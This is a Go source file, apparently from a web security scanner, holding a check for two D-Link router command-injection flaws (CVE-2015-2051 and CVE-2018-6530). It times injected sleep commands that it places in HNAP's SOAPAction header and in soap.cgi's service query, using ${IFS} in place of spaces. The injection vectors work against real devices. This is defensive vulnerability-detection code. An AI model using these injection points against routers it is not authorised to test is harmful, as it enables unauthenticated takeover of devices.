package apps

import (
	"bytes"
	"context"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DLinkRouter{}) }

const (
	ruleDLinkHNAP = "app.dlink.cve-2015-2051"
	ruleDLinkSOAP = "app.dlink.cve-2018-6530"
	// dlinkUPnPPort is where these routers serve UPnP's SOAP and events.
	dlinkUPnPPort = "49152"
	hnapAction    = "http://purenetworks.com/HNAP1/GetDeviceSettings"
	wanIPAction   = `"urn:schemas-upnp-org:service:WANIPConnection:1#GetStatusInfo"`
)

// dlinkServer is the Server header of D-Link's DIR routers, with the
// model: "Linux, HTTP/1.1, DIR-645 Ver 1.04", and "Linux, UPnP/1.0, ..." on
// the UPnP port.
var dlinkServer = regexp.MustCompile(`^Linux, (?:HTTP|UPnP)/1\.[01], ([A-Z]+-[0-9A-Z]+)`)

// dlinkPage matches a page of a D-Link device, or one that calls HNAP.
var dlinkPage = regexp.MustCompile(`(?i)<title>\s*D-Link|/HNAP1|support\.dlink\.com|www\.dlink\.com`)

// DLinkRouter checks D-Link's DIR routers for commands run before any
// sign-in, each asked to sleep and timed:
//
//   - CVE-2015-2051: HNAP (/HNAP1/) puts the action named in the SOAPAction
//     header in a shell command, and skips the sign-in for an action that
//     starts as GetDeviceSettings does. `sleep n` after it is the probe.
//     Asked wherever a page names D-Link or HNAP (some models' servers
//     don't name themselves).
//   - CVE-2018-6530: soap.cgi, on the UPnP port, puts the service in its
//     query in the shell command that removes its temporary script. The
//     query isn't decoded, so the command's space is ${IFS}.
//
// The UPnP port (49152) is asked on the target's host when the web
// interface is the target; it's often reachable only from inside.
// Validated on the DIR-645 1.04B12 and 1.05B01 (fixed) and the DIR-868L
// 1.12B04 in test/labs/firmware.
type DLinkRouter struct{}

func (DLinkRouter) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.dlink-router",
		Name: "D-Link router command injection (CVE-2015-2051, CVE-2018-6530)",
		Description: "On D-Link routers, puts a sleep in HNAP's SOAPAction header and in the service of the UPnP " +
			"port's soap.cgi, timed: the answer delayed as asked is the finding. Nothing but sleep runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "dlink", "device", "cmdi", "rce"},
		Rules:         []string{ruleDLinkHNAP, ruleDLinkSOAP},
	}
}

func (DLinkRouter) Run(ctx context.Context, env *engine.Env) error {
	model, dlink := pageHeader(env, "Server", dlinkServer)
	named := false
	for _, ex := range pages(env) {
		named = named || dlinkPage.Match(ex.Body)
	}
	if dlink || named {
		dlinkHNAP(ctx, env)
	}
	if !dlink {
		return nil
	}
	origins := []string{env.Target.Scheme + "://" + env.Target.Host}
	if env.Target.Port() != dlinkUPnPPort {
		origins = append(origins, "http://"+net.JoinHostPort(env.Target.Hostname(), dlinkUPnPPort))
	}
	for _, origin := range origins {
		if err := ctx.Err(); err != nil {
			return err
		}
		if dlinkSOAP(ctx, env, origin, model) {
			return nil
		}
	}
	return nil
}

// dlinkHNAP looks for HNAP's answer to anyone, then times the header.
func dlinkHNAP(ctx context.Context, env *engine.Env) {
	hnap := env.Target.ResolveReference(&url.URL{Path: "/HNAP1/"}).String()
	info, err := env.HTTP.Get(ctx, hnap)
	if err != nil || info.Response.StatusCode != http.StatusOK || !bytes.Contains(info.Body, []byte("purenetworks.com/HNAP1")) {
		return
	}
	action := func(secs int) string { return `"` + hnapAction + "/`sleep " + strconv.Itoa(secs) + "`\"" }
	res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, hnap, strings.NewReader("<x/>"))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "text/xml")
		req.Header.Set("SOAPAction", action(secs))
		return req, nil
	})
	if res == nil {
		return
	}
	data := map[string]string{}
	for _, tag := range []string{"VendorName", "ModelName", "FirmwareVersion"} {
		if m := regexp.MustCompile(`<` + tag + `>([^<]{1,80})<`).FindSubmatch(info.Body); m != nil {
			data[tag] = string(m[1])
		}
	}
	emitSlept(env, ruleDLinkHNAP, "HNAP's SOAPAction header", "SOAPAction: "+action(res.Seconds),
		finding.Location{URL: hnap, Method: http.MethodPost, Parameter: "SOAPAction", ParameterIn: "header"}, res, ex, data)
}

func dlinkSOAP(ctx context.Context, env *engine.Env, origin, model string) bool {
	service := func(secs int) string { return "WANIPConn1;sleep${IFS}" + strconv.Itoa(secs) + ";" }
	res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, origin+"/", strings.NewReader(
			`<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>`+
				`<u:GetStatusInfo xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1"/></s:Body></s:Envelope>`))
		if err != nil {
			return nil, err
		}
		req.URL.Opaque = "/soap.cgi?service=" + service(secs) // as written: it isn't decoded
		req.Header.Set("Content-Type", "text/xml")
		req.Header.Set("SOAPAction", wanIPAction)
		return req, nil
	})
	if res == nil {
		return false
	}
	emitSlept(env, ruleDLinkSOAP, "soap.cgi's service", service(res.Seconds),
		finding.Location{URL: origin + "/soap.cgi", Method: http.MethodPost, Parameter: "service", ParameterIn: "query"},
		res, ex, map[string]string{"model": model})
	return true
}
